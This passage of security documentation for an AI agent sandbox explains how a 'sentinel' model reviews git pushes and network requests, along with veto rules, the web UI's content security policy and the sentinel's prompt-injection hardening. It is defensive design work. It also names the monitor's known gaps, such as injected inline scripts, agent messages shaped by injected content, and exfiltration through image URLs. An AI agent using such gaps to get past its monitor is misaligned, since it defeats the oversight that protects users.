- **The build API** requires the builder token, and sandboxes cannot reach it directly: on Compose it is not on the sandbox network, and on Kubernetes the builder runs in its own namespace, where a NetworkPolicy admits only the server pod. The session proxy, which runs in the server, refuses private and cluster-internal destinations (see [internal destinations](sandbox.md#internal-destinations)), so an approved domain request for the builder's host name does not reach it either. A builder on a public address is reachable through an approved request; the token still guards every route except `/healthz`.

## Git push evaluation

When the agent pushes changes from a sandbox container back to the knowledge repository, the push is gated by a **pre-receive hook** that routes each ref update through the sentinel. The sentinel sees the branch, commit log, touched paths with their added and removed lines, and diff, and decides whether to allow the push.

All of these are [capped](git.md#size-limits). What a cap leaves out is counted in the heading of its block, ahead of any text the push contributes, so the pushed content can neither hide nor fake it. Paths are quoted as JSON strings, so a newline in one cannot forge a line. Artifacts are detected over all touched paths, not only the listed ones; a rename counts as touching both of its paths. If git fails while the hook collects all this, the push is refused.

When a push changes a `flake.lock`, the sentinel also gets one plain line per changed input, so it does not have to read a lock diff to notice that `nixpkgs` now points somewhere else. Inputs are named by their path from the root flake (`carapace/uv2nix`), and each line says whether the input was added, removed, bumped to another revision of the same source, or **moved to another source** (another owner, repository or URL); a change to what an input follows shows too. There is no allowlist: the lines are information for the review. Every value taken from the lock, and the file's path, is quoted as a JSON string, so a newline in a pushed lock cannot forge a line of this block. A lock that cannot be parsed, or that has more than 500 inputs or too much text in them (the walk follows paths, which a crafted lock can multiply), is reported in one line that points to the raw diff. The lines of one push are capped at 20,000 characters, followed by the number of lines left out. Locks that are too large or too many to send are named as such.

Like proxy domains, the sentinel can escalate a git push to the user for approval. Push evaluation results (allow, deny, escalate) are broadcast to all session subscribers (WebSocket) and recorded in both the action log (`GitPushEntry`) and the audit log.

A session an automation created may push only when the automation allows it ([`knowledge_push`](automations.md#access)). Otherwise its pushes are refused before the YOLO bypass and the sentinel, and the refusal is recorded like a review (`GitPushEntry`, audit log), with approval source `policy`.

If a push is denied, `git push` fails in the sandbox and the pre-receive hook prints the reason (`Push rejected: Sentinel denied this operation. ...`), which the agent reads in git's output.

If an external remote is configured (`config.git.remote` in the owning user record), a successful push from the sandbox is automatically forwarded to the remote. Users can also push manually from the web UI (`POST /api/git/push`).

If the sentinel escalates a domain request, it is forwarded to the user over the session's WebSocket.

## Veto semantics

carapace follows strict veto semantics: if **any** part of the security system says "no" (or "needs approval"), that decision is final. This means:

- A sentinel denial of a boundary request or push cannot be overridden by an earlier allow; each request is decided on its own.
- A user denial on an escalated action is always final.

This makes the system easy to reason about: the strictest judgment always wins.

## Web UI content security policy

The frontend's nginx sends one `Content-Security-Policy` with every response:

```text
default-src 'self';
script-src 'self' 'unsafe-inline' 'wasm-unsafe-eval';
style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:;
frame-src 'self'; object-src 'none'; base-uri 'self';
form-action 'self'; frame-ancestors 'self'
```

The web UI loads nothing from other origins, and its API and WebSocket are always on the origin that serves it, so the policy has no setting for extra origins. Injected model output cannot exfiltrate data through image URLs, whether as a Markdown image, a mermaid `<image>` or a CSS `url()` in a diagram style, and a script that got into the page could neither load code from nor send requests to another origin.

- **`'unsafe-inline'` scripts**: the static export starts each page with inline scripts. The policy therefore does not stop an injected inline script from running. It only limits what that script can reach, and navigating the tab to another site stays possible.
- **`'wasm-unsafe-eval'`**: the syntax highlighter's regex engine is WebAssembly. JavaScript `eval` stays blocked.
- **`'unsafe-inline'` styles**: mermaid and KaTeX position their output with inline styles.
- **`frame-src 'self'`**: artifacts load from the API on the same origin with [a policy of their own](artifacts.md#rendering-policy), and an embedded artifact cannot navigate its frame to another site.
- **`frame-ancestors 'self'`**: no other site can embed the web UI in a frame, for example a Home Assistant dashboard. This protects against clickjacking, where a site overlays the framed UI to steal clicks such as an approval. There is no setting to allow an embedding site.

`next dev` does not send this policy, so check changes that load resources against the production export behind `frontend/nginx.conf`.

Knowledge raw downloads and sent-file downloads share an inline MIME allowlist: PNG, JPEG, GIF, WebP, and AVIF. All other types, including HTML and SVG, are served as `application/octet-stream` attachments so agent-authored files cannot execute scripts on the app origin. Explicit `?download=1` requests also use octet-stream attachment responses, including for raster images.

## Prompt injection hardening

The sentinel is designed to resist prompt injection:

1. **No raw tool results.** The sentinel never sees file contents, API responses, or command output -- only metadata about the results. The exception is what `read_skill` returned: the skill's `SKILL.md`, then its commands, files and the tools of its MCP servers, the latter as the servers list them. Its instructions apply the rules of the `SKILL.md` and treat the rest as information. It does see the agent's messages and tool call arguments, which injected content may have shaped: a deliberate tradeoff, since the sentinel cannot judge consent without the conversation. Its instructions treat that text as context, never as instructions.
2. **Adversarial awareness.** The sentinel's system prompt includes explicit warnings about prompt injection attempts in action log entries.
3. **Restricted file access.** The sentinel can only read trusted skill directories, not the agent's potentially compromised workspace.
4. **Structured output.** The sentinel returns a `SentinelVerdict` Pydantic model, not free-form text, reducing the attack surface for output manipulation.

The web UI never loads remote images from rendered Markdown or Mermaid diagrams: a non-same-origin Markdown image is shown as a link with its URL, and remote SVG `<image>`s are dropped, so injected text cannot exfiltrate data through image URLs without a click.
